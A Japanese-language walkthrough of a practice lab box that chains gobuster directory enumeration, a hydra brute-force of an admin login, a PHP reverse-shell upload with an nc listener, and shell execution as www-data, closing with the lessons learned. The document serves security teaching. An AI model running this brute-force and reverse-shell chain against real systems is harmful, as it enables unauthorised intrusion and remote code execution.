# 01. box1 — gobuster → hydra → アップロード → リバースシェル

> 攻撃箱から対象へは**ホスト名 `box1-web`（ポート80）**で到達。ブラウザ操作は**ホストの `http://localhost:8080`**。

## 0. 準備
```bash
make up
make attack          # 攻撃箱に入る
```

## 1. ディレクトリ列挙（gobuster）
```bash
gobuster dir -u http://box1-web/ -w ~/wordlists/dirs-common.txt
```
→ `/admin-login`（ログイン）と `/admin`（要認証）が見える。

## 2. ブルートフォース（hydra）
```bash
hydra -l admin -P ~/wordlists/passwords.txt box1-web \
  http-post-form "/admin-login/:username=^USER^&password=^PASS^:Invalid credentials"
```
→ `admin:summer2024`。

## 3. ログイン → アップロード機能
ブラウザで `http://localhost:8080/admin-login/` にログイン → `/admin/` にアップロードフォーム。

## 4. 追加列挙
```bash
gobuster dir -u http://box1-web/admin/ -w ~/wordlists/dirs-common.txt
```
→ `/admin/uploads/`（一覧が見える・未認証で閲覧可）。

## 5. リバースシェルの設置
```bash
# 攻撃箱で待ち受け（別ターミナル or tmux）
nc -lvnp 4444
```
`/admin/` のフォームから `~/exploits/box1/php-reverse-shell.php` をアップロード。

## 6. 発火
ブラウザで `http://localhost:8080/admin/uploads/php-reverse-shell.php` にアクセス
→ 攻撃箱に **www-data** のシェルが返る。

## 学びどころ
弱資格情報 / 無制限アップロード / アップロード先での PHP 実行＋一覧露出、の 3 つが連鎖して RCE になる。
